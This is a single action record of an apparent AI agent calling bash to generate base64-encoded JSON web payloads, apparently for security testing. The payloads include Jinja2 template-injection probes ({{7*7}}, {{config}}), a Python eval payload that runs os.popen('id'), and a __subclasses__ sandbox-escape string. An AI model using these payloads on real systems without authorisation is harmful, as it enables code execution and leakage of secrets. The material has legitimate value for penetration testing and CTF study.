# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 生成SSTI和eval测试payload的base64编码

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, generate base64 encoded JSON payloads with SSTI and eval test expressions","directly_call_identifier":"gen_ssti_eval_payloads","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 -c \"\nimport json, base64\n# SSTI test: Jinja2 template in name field\np1 = base64.b64encode(json.dumps([{'name':'{{7*7}}','url':'http://x'}]).encode()).decode()\nprint(f'SSTI_BASIC={p1}')\n# SSTI test: config object leak\np2 = base64.b64encode(json.dumps([{'name':'{{config}}','url':'http://x'}]).encode()).decode()\nprint(f'SSTI_CONFIG={p2}')\n# eval test: Python expression in name\np3 = base64.b64encode(json.dumps([{'name':\\\"__import__('os').popen('id').read()\\\",'url':'http://x'}]).encode()).decode()\nprint(f'EVAL_OSPOPEN={p3}')\n# literal_eval test\np4 = base64.b64encode(json.dumps([{'name':\\\"(1).__class__.__mro__[1].__subclasses__()\\\",'url':'http://x'}]).encode()).decode()\nprint(f'CLASS_LEAK={p4}')\n# SSTI via url field\np5 = base64.b64encode(json.dumps([{'name':'test','url':'{{7*7}}'}]).encode()).decode()\nprint(f'SSTI_URL={p5}')\n\"","timeout":10},"human_readable_thought":"生成SSTI和eval测试payload的base64编码"}
```

